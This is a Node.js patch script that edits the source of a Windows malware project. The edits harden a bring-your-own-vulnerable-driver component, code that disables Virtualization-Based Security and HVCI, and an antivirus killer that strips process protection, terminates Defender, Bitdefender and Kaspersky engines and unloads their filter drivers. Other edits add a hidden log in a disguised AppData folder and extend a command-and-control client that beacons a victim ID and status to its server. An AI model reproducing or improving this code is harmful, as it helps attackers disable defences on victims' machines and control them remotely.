  `    // 0x42 is SystemBigPoolInformation: { Count; {Addr, Size, Tag, Pad}[] }.
    // The layout is fixed, so no autodetect.
    (void)sizeof(PE1);

    for (SIZE_T i = 0; i < pi->Count; i++) {
        auto* e = (PE2*)(ent + i * sizeof(PE2));
        ULONGLONG va = e->Addr; SIZE_T sz = e->Size; ULONG tag = e->Tag;
        if (tag != 'Proc' || sz < 0x400 || sz > 0x4000) continue;`);

E('byovd/section-cap', 'src/byovd.cpp',
  '        if (!len || len > 0x200000) continue;',
  '        if (!len || len > 0x800000) continue;');

E('byovd/vbsoff-verify', 'src/byovd.cpp',
  `bool VbsOff() {
    DWORD z = 0;
    RegSetKeyValueW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\\\CurrentControlSet\\\\Control\\\\DeviceGuard\\\\Scenarios\\\\HypervisorEnforcedCodeIntegrity",
        L"Enabled", REG_DWORD, &z, 4);
    RegSetKeyValueW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\\\CurrentControlSet\\\\Control\\\\DeviceGuard",
        L"EnableVirtualizationBasedSecurity", REG_DWORD, &z, 4);
    return true;
}`,
  `bool VbsOff() {
    DWORD z = 0, got = 1, sz = sizeof(got);
    const wchar_t* k1 = L"SYSTEM\\\\CurrentControlSet\\\\Control\\\\DeviceGuard\\\\Scenarios\\\\HypervisorEnforcedCodeIntegrity";
    const wchar_t* k2 = L"SYSTEM\\\\CurrentControlSet\\\\Control\\\\DeviceGuard";
    RegSetKeyValueW(HKEY_LOCAL_MACHINE, k1, L"Enabled", REG_DWORD, &z, 4);
    RegSetKeyValueW(HKEY_LOCAL_MACHINE, k1, L"Locked", REG_DWORD, &z, 4);
    RegSetKeyValueW(HKEY_LOCAL_MACHINE, k2, L"EnableVirtualizationBasedSecurity", REG_DWORD, &z, 4);
    if (RegGetValueW(HKEY_LOCAL_MACHINE, k1, L"Enabled", RRF_RT_REG_DWORD, nullptr, &got, &sz) != ERROR_SUCCESS)
        return false;
    return got == 0;
}`);

/* ============================ avkill.cpp ============================ */
E('avkill/alive-scope', 'src/avkill.cpp',
  `bool AvAlive() {
    for (auto* n : kProcs) if (FindPid(n)) return true;
    return false;
}`,
  `bool AvAlive() {
    // SecurityHealthService is the Defender UI and outlives the engine, so it is
    // not a signal. Only real engines count.
    static const wchar_t* kEngine[] = {
        L"vsserv.exe", L"bdservicehost.exe", L"avp.exe", L"avpui.exe",
        L"MsMpEng.exe", L"MsSense.exe", L"klnagent.exe"
    };
    for (auto* n : kEngine) if (FindPid(n)) return true;
    return false;
}`);

E('avkill/killall-order', 'src/avkill.cpp',
  `// one-way: callbacks -> selfdef -> services -> kill -> filters
bool AvKillAll(int rounds) {
    KUnlinkCallbacks();
    for (auto* s : kSelfDef) KUnloadDriverByName(s);
    AvDisableServices();

    bool any = false;
    for (int r = 0; r < rounds; r++) {
        for (auto* n : kProcs) {
            DWORD pid = FindPid(n);
            if (!pid) continue;
            KUnprotectPid(pid, n);
            HANDLE h = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
            if (!h) continue;
            TerminateProcess(h, 0);
            WaitForSingleObject(h, 2000);
            CloseHandle(h);
            any = true;
        }
        Sleep(600);
    }
    for (auto* f : kFlt) KFltUnregister(f);
    return any;
}`,
  `// callbacks -> PPL clear -> services -> kill -> filters -> verify
bool AvKillAll(int rounds) {
    int dead = 0, live = 0;

    KUnlinkCallbacks();
    AvDisableServices();

    for (int r = 0; r < rounds; r++) {
        for (auto* n : kProcs) {
            DWORD pid = FindPid(n);
            if (!pid) continue;
            if (!KUnprotectPid(pid, n)) LogAv(n, L"unprotect");
            HANDLE h = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
            if (!h) { LogAv(n, L"open"); live++; continue; }
            TerminateProcess(h, 0);
            WaitForSingleObject(h, 2000);
            CloseHandle(h);
            dead++;
        }
        Sleep(600);
    }

    // owners are gone: drop the minifilters so drops stop being scanned
    for (auto* f : kFlt) if (KFltUnregister(f) <= 0) LogAv(f, L"flt");

    // self-defence drivers unload only after their services are stopped
    for (auto* s : kSelfDef) if (!KUnloadDriverByName(s)) LogAv(s, L"unload");

    if (AvAlive()) { live++; LogAv(L"result", L"av-alive"); }
    else LogAv(L"result", L"av-dead");
    (void)dead;
    return live == 0;
}`);

E('avkill/logav', 'src/avkill.cpp',
  'bool AvAlive() {',
  `// avkill has no access to main's Log(); its own bounded file is enough here
static void LogAv(const wchar_t* tag, const wchar_t* what) {
    wchar_t ad[MAX_PATH];
    if (!GetEnvironmentVariableW(L"APPDATA", ad, MAX_PATH)) return;
    std::wstring p = std::wstring(ad) + L"\\\\Microsoft\\\\Windows\\\\SysCache\\\\w.log";
    HANDLE f = CreateFileW(p.c_str(), FILE_APPEND_DATA,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    SetFilePointer(f, 0, nullptr, FILE_END);
    wchar_t b[160];
    int n = wsprintfW(b, L"        av %s %s\\r\\n", what, tag);
    DWORD w; WriteFile(f, b, (DWORD)(n * sizeof(wchar_t)), &w, nullptr);
    CloseHandle(f);
}

bool AvAlive() {`);

E('avkill/intact-use', 'src/avkill.cpp',
  '    for (auto* f : kFlt) if (KFltUnregister(f) <= 0) LogAv(f, L"flt");',
  '    if (ServicesIntact()) LogAv(L"services", L"still-enabled");\n    for (auto* f : kFlt) if (KFltUnregister(f) <= 0) LogAv(f, L"flt");');

/* ============================ c2.cpp ============================ */
E('c2/ua', 'src/c2.cpp',
  '    HINTERNET s = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,',
  '    HINTERNET s = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,');

E('c2/hmac-check', 'src/c2.cpp',
  `    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_SHA256_ALGORITHM, nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG) < 0) return;
    BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&cb, sizeof(cb), &ol, 0);
    std::vector<BYTE> o(cb);`,
  `    memset(out, 0, 32);
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_SHA256_ALGORITHM, nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG) < 0) return;
    if (BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&cb, sizeof(cb), &ol, 0) < 0 ||
        !cb || cb > 0x10000) { BCryptCloseAlgorithmProvider(a, 0); return; }
    std::vector<BYTE> o(cb);`);

E('c2/derivekey', 'src/c2.cpp',
  `    char seed[192];
    wsprintfA(seed, "%s|%lu", (char*)std::string(guid, guid + wcslen(guid)).c_str(), vol);
    Hmac((const BYTE*)BUILD_TAG, (DWORD)strlen(BUILD_TAG), (const BYTE*)seed, (DWORD)strlen(seed), g_key);`,
  `    // MachineGuid is UTF-16. Casting it to char* and using %s truncates at the
    // first NUL, leaving one hex character of entropy. Hash the raw bytes.
    BYTE seed[520]; DWORD n = (DWORD)(wcslen(guid) * sizeof(wchar_t));
    if (n > sizeof(seed) - 4) n = sizeof(seed) - 4;
    memcpy(seed, guid, n);
    memcpy(seed + n, &vol, 4); n += 4;
    Hmac((const BYTE*)BUILD_TAG, (DWORD)strlen(BUILD_TAG), seed, n, g_key);`);

E('c2/exec-bounds', 'src/c2.cpp',
  `static void Exec(const std::vector<BYTE>& blk) {
    if (blk.size() < 11) return;`,
  `static void Exec(const std::vector<BYTE>& blk) {
    if (blk.size() < 43) return;          // 8 seq + 1 cmd + 2 arg + 32 mac`);

E('c2/seq-rollback', 'src/c2.cpp',
  '    if (seq <= g_seq) return;',
  `    // a server redeploy restarts at 1; treat a large backwards jump as a reset
    if (seq <= g_seq) {
        if (g_seq - seq < 4096) return;
        g_seq = 0;
    }`);

E('c2/status-report', 'src/c2.cpp',
  '    std::wstring url = std::wstring(C2_PATH) + L"?id=" + CfgVictimId() + L"&s=" + std::to_wstring(g_seq);',
  `    std::wstring url = std::wstring(C2_PATH) + L"?id=" + CfgVictimId() + L"&s=" + std::to_wstring(g_seq);
    if (pStatus) {
        std::wstring st = pStatus();
        std::string nb(st.begin(), st.end());
        std::vector<BYTE> raw(nb.begin(), nb.end());
        std::wstring enc(B64(raw).begin(), B64(raw).end());
        url += L"&st=" + enc;
    }`);

E('c2/init-unvoid', 'src/c2.cpp',
  '    (void)pStatus;\n',
  '');

/* ============================ apply ============================ */
function die(msg) { console.error('FATAL: ' + msg); process.exit(1); }

const touched = new Set(EDITS.map((e) => e.file));
for (const f of touched) if (!existsSync(r(f))) die(`missing ${f}`);

const src = new Map([...touched].map((f) => [f, rd(f)]));
if (src.get('src/main.cpp').includes(SENTINEL)) die('already applied (sentinel found)');

const results = [];
for (const e of EDITS) {
  const buf = src.get(e.file);
  let out, hits;

  if (e.re) {
    const m = buf.match(new RegExp(e.re.source, e.re.flags.includes('g') ? e.re.flags : e.re.flags + 'g'));
    hits = m ? m.length : 0;
    out = buf.replace(e.re, e.replace);
  } else {
    hits = buf.split(e.find).length - 1;
    out = hits ? buf.split(e.find).join(e.replace) : buf;
  }

  if (hits !== e.count) {
    results.push({ ...e, hits, ok: false });
    continue;
  }
  src.set(e.file, out);
  results.push({ ...e, hits, ok: true });
}

const bad = results.filter((x) => !x.ok);
for (const x of results) {
  const mark = x.ok ? 'ok  ' : 'MISS';
  console.log(`${mark} ${String(x.hits)}/${x.count}  ${x.id}`);
}

if (bad.length) {
  console.log(`\n${bad.length} edit(s) did not match. Nothing written.`);
  for (const x of bad) {
    console.log(`\n--- ${x.id} (${x.file}) ---`);
    console.log('expected ' + x.count + ', found ' + x.hits);
    console.log('find: ' + (x.find ?? x.re.source).slice(0, 200));
  }
  process.exit(1);
}

if (DRY) { console.log('\ndry run: all edits match, nothing written'); process.exit(0); }

const stamp = new Date().toISOString().replace(/[:.]/g, '-');
const dir = join(BACKUPS, stamp);
mkdirSync(dir, { recursive: true });
for (const f of touched) {
  const dst = join(dir, f + '.orig');
  mkdirSync(join(dst, '..'), { recursive: true });
  copyFileSync(r(f), dst);
}

for (const [f, buf] of src) writeFileSync(r(f), buf + (f === 'src/cfg.h' ? '\n' + SENTINEL + '\n' : ''));

// post-conditions: the corruption markers must be gone
const main = rd('src/main.cpp');
const post = [
  ['no patch text', !main.includes("' 'entry attach'") && !main.includes('# Protect() rewrite')],
  ['one Protect()', (main.match(/static void Protect\(DWORD pid\)/g) || []).length === 1],
  ['no doubled quote', !main.includes("L''")],
  ['tail closes', main.trimEnd().endsWith('}')],
  ['balanced braces', (main.split('{').length === main.split('}').length)],
  ['compat has no QUNS typedef', !rd('src/compat.h').includes('typedef enum _PJ_QUNS')],
];
let badPost = 0;
for (const [name, ok] of post) {
  console.log(`${ok ? 'ok  ' : 'FAIL'} post: ${name}`);
  if (!ok) badPost++;
}

console.log(`\napplied ${results.length} edits to ${touched.size} files`);
console.log('backup: ' + dir);
if (badPost) { console.log('post-checks failed; revert with: node patch.mjs --revert'); process.exit(1); }
console.log('revert with: node patch.mjs --revert');